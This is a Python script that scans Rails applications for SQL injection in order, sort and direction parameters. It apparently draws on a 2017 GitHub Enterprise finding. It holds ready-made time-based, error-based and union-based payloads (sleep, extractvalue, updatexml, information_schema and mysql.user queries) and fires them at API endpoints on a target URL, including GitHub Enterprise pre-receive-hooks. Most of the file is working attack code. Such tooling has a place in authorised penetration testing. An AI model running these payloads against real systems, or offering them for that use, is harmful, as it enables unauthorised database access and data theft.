#!/usr/bin/env python3
"""
rails_sqli_test.py

Rails ActiveRecord SQL Injection Testing Module
Tests Rails-specific SQL injection vulnerabilities

Based on GitHub Enterprise SQL Injection (Orange Tsai, 2017)
Tests for:
- ActiveRecord order() method SQL injection
- Unsafe string interpolation in SQL queries
- Scope methods with user-controlled parameters
- API endpoints with sort/order parameters
"""

import os
import sys
import json
import requests
from urllib.parse import urlparse, urljoin, quote, parse_qs
from datetime import datetime
import time

def ensure_dir(path):
    if not os.path.exists(path):
        os.makedirs(path, exist_ok=True)

# Rails SQL injection payloads
RAILS_SQLI_PAYLOADS = {
    'order_injection': [
        # Direct SQL injection in order parameter
        "id,(select 1 from information_schema.tables limit 1,1)",
        "id,if(user()='root@localhost',sleep(5),user())",
        "id,(select count(*) from information_schema.tables)",
        "id,extractvalue(1,concat(0x7e,version(),0x7e))",
    ],
    'sort_injection': [
        # Sort parameter injection
        "id,(select 1)",
        "id,if(1=1,sleep(2),0)",
        "id,(select table_name from information_schema.tables limit 0,1)",
    ],
    'direction_injection': [
        # Direction parameter injection (ASC/DESC)
        "ASC,(select 1)",
        "DESC,(select 1)",
        "ASC,if(1=1,sleep(2),0)",
    ],
    'time_based': [
        # Time-based blind SQL injection
        "id,if(user()='root@localhost',sleep(5),user())",
        "id,if(database()='test',sleep(5),0)",
        "id,if((select count(*) from information_schema.tables)>0,sleep(3),0)",
    ],
    'error_based': [
        # Error-based SQL injection
        "id,extractvalue(1,concat(0x7e,version(),0x7e))",
        "id,updatexml(1,concat(0x7e,user(),0x7e),1)",
        "id,(select 1 from (select count(*),concat(version(),floor(rand(0)*2))x from information_schema.tables group by x)a)",
    ],
    'union_based': [
        # Union-based (if possible)
        "id)union(select(1),(2),(3))--",
        "id)union(select(null),version(),(null))--",
    ],
}

# Common Rails API endpoints with sort/order parameters
RAILS_API_PATTERNS = [
    '/api/v3/organizations/{id}/pre-receive-hooks',
    '/api/v3/organizations/{id}/hooks',
    '/api/v3/repos/{owner}/{repo}/hooks',
    '/api/v3/users/{username}/repos',
    '/api/v3/search/repositories',
    '/api/v3/search/users',
    '/api/v3/search/code',
    '/api/v1/users',
    '/api/v1/repositories',
    '/api/v1/issues',
    '/api/v1/pull_requests',
]

def test_rails_order_injection(endpoint_url, param_name, payload, session, access_token=None):
    """Test Rails order() method SQL injection."""
    result = {
        'endpoint': endpoint_url,
        'param': param_name,
        'payload': payload,
        'status_code': None,
        'sqli_detected': False,
        'time_based': False,
        'error_based': False,
        'response_time': None,
        'error_message': None,
        'error': None
    }
    
    # Build test URL
    params = {param_name: payload}
    if access_token:
        params['access_token'] = access_token
    
    try:
        start_time = time.time()
        resp = session.get(endpoint_url, params=params, timeout=15, verify=False, allow_redirects=True)
        elapsed = time.time() - start_time
        
        result['status_code'] = resp.status_code
        result['response_time'] = round(elapsed, 3)
        
        # Check for time-based SQL injection
        if 'sleep' in payload.lower() and elapsed > 4.0:
            result['sqli_detected'] = True
            result['time_based'] = True
        
        # Check for error-based SQL injection
        error_indicators = [
            'mysql',
            'sql syntax',
            'database',
            'information_schema',
            'extractvalue',
            'updatexml',
            'XPATH syntax error',
        ]
        
        for error in error_indicators:
            if error.lower() in resp.text.lower():
                result['sqli_detected'] = True
                result['error_based'] = True
                result['error_message'] = error
                break
        
        # Check for union-based (data in response)
        if 'union' in payload.lower():
            if any(indicator in resp.text.lower() for indicator in ['information_schema', 'mysql', 'table_name']):
                result['sqli_detected'] = True
        
        # Check for server errors (might indicate SQL error)
        if resp.status_code == 500:
            if 'error' in resp.text.lower() or 'exception' in resp.text.lower():
                result['sqli_detected'] = True
    
    except requests.exceptions.Timeout:
        result['error'] = 'Timeout'
        # Timeout might indicate time-based SQLi
        if 'sleep' in payload.lower():
            result['sqli_detected'] = True
            result['time_based'] = True
    except Exception as e:
        result['error'] = str(e)
    
    return result

def test_rails_api_endpoint(base_url, endpoint_pattern, session, access_token=None):
    """Test a Rails API endpoint for SQL injection vulnerabilities."""
    results = []
    
    # Replace common placeholders
    endpoint = endpoint_pattern.replace('{id}', '1')
    endpoint = endpoint.replace('{owner}', 'test')
    endpoint = endpoint.replace('{repo}', 'test')
    endpoint = endpoint.replace('{username}', 'test')
    
    full_endpoint = urljoin(base_url, endpoint)
    
    # Test common parameter names
    param_names = ['sort', 'order', 'order_by', 'sort_by', 'direction']
    
    for param_name in param_names:
        # Test with basic payload
        payload = f"id,(select 1)"
        result = test_rails_order_injection(full_endpoint, param_name, payload, session, access_token)
        result['endpoint_pattern'] = endpoint_pattern
        result['param_name'] = param_name
        results.append(result)
    
    return results

def test_github_enterprise_pattern(base_url, session, access_token=None):
    """Test the specific GitHub Enterprise vulnerability pattern."""
    results = []
    
    # The vulnerable endpoint from the writeup
    endpoint = f"{base_url}/api/v3/organizations/1/pre-receive-hooks"
    
    # Test the exact payloads from the writeup
    test_payloads = [
        "id,(select 1 from information_schema.tables limit 1,1)",
        "id,(select 1 from mysql.user limit 1,1)",
        "id,if(user()='github@localhost',sleep(5),user())",
    ]
    
    for payload in test_payloads:
        result = test_rails_order_injection(endpoint, 'sort', payload, session, access_token)
        result['test_type'] = 'github_enterprise_pattern'
        results.append(result)
    
    return results

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 rails_sqli_test.py <BASE_URL> [endpoint] [param] [access_token]")
        print("Example: python3 rails_sqli_test.py http://target.com /api/v3/users sort")
        print("Example: python3 rails_sqli_test.py http://target.com /api/v3/organizations/1/pre-receive-hooks sort <token>")
        sys.exit(1)
    
    base_url = sys.argv[1]
    if not base_url.startswith('http'):
        base_url = f"http://{base_url}"
    
    endpoint = sys.argv[2] if len(sys.argv) > 2 else None
    param_name = sys.argv[3] if len(sys.argv) > 3 else 'sort'
    access_token = sys.argv[4] if len(sys.argv) > 4 else None
    
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    results_dir = f"rails_sqli_results_{timestamp}"
    ensure_dir(results_dir)
    
    print("=" * 60)
    print("Rails ActiveRecord SQL Injection Testing")
    print("=" * 60)
    print(f"Target: {base_url}")
    if endpoint:
        print(f"Endpoint: {endpoint}")
    print(f"Parameter: {param_name}")
    if access_token:
        print(f"Access Token: {access_token[:8]}...")
    print("")
    print("[*] ADVANCED MODULE - Testing Rails-specific SQL injection")
    print("    Based on GitHub Enterprise SQL Injection (Orange Tsai, 2017)")
    print("    Tests: order(), sort, direction parameters")
    print("")
    
    session = requests.Session()
    session.headers.update({
        'User-Agent': 'RailsSQLiTest/1.0',
        'Accept': 'application/vnd.github.eye-scream-preview',  # GitHub API header
        'X-Candidate-Email': os.environ.get('EMAIL', 'test@example.com')
    })
    
    all_results = []
    
    if endpoint:
        # Test specific endpoint
        full_endpoint = urljoin(base_url, endpoint) if not endpoint.startswith('http') else endpoint
        
        print(f"[*] Testing specific endpoint: {full_endpoint}")
        for payload_type, payloads in RAILS_SQLI_PAYLOADS.items():
            print(f"  → {payload_type}...")
            for payload in payloads[:2]:  # Limit to 2 per type
                result = test_rails_order_injection(full_endpoint, param_name, payload, session, access_token)
                result['payload_type'] = payload_type
                all_results.append(result)
                
                if result.get('sqli_detected'):
                    print(f"    [CRITICAL] {payload_type}: SQL injection detected!")
                    if result.get('time_based'):
                        print(f"      Time-based SQLi confirmed (delay: {result['response_time']}s)")
                    if result.get('error_based'):
                        print(f"      Error-based SQLi confirmed")
    else:
        # Test common Rails API patterns
        print("[*] Testing common Rails API endpoints...")
        for endpoint_pattern in RAILS_API_PATTERNS[:5]:  # Limit to 5
            print(f"  → {endpoint_pattern}...")
            results = test_rails_api_endpoint(base_url, endpoint_pattern, session, access_token)
            all_results.extend(results)
            
            detected = [r for r in results if r.get('sqli_detected')]
            if detected:
                print(f"    [CRITICAL] SQL injection detected in {endpoint_pattern}!")
        
        # Test GitHub Enterprise specific pattern
        print("\n[*] Testing GitHub Enterprise vulnerability pattern...")
        github_results = test_github_enterprise_pattern(base_url, session, access_token)
        all_results.extend(github_results)
        
        detected = [r for r in github_results if r.get('sqli_detected')]
        if detected:
            print(f"  [CRITICAL] GitHub Enterprise pattern detected!")
    
    # Save results
    summary_path = os.path.join(results_dir, 'rails_sqli_summary.json')
    with open(summary_path, 'w') as f:
        json.dump({
            'base_url': base_url,
            'endpoint': endpoint,
            'param': param_name,
            'timestamp': timestamp,
            'total_tests': len(all_results),
            'sqli_detected': len([r for r in all_results if r.get('sqli_detected')]),
            'time_based': len([r for r in all_results if r.get('time_based')]),
            'error_based': len([r for r in all_results if r.get('error_based')]),
            'test_results': all_results
        }, f, indent=2)
    
    print(f"\n[*] Results saved to: {summary_path}")
    print(f"\nSummary:")
    print(f"  Total tests: {len(all_results)}")
    print(f"  SQL injection detected: {len([r for r in all_results if r.get('sqli_detected')])}")
    print(f"  Time-based: {len([r for r in all_results if r.get('time_based')])}")
    print(f"  Error-based: {len([r for r in all_results if r.get('error_based')])}")

if __name__ == "__main__":
    main()



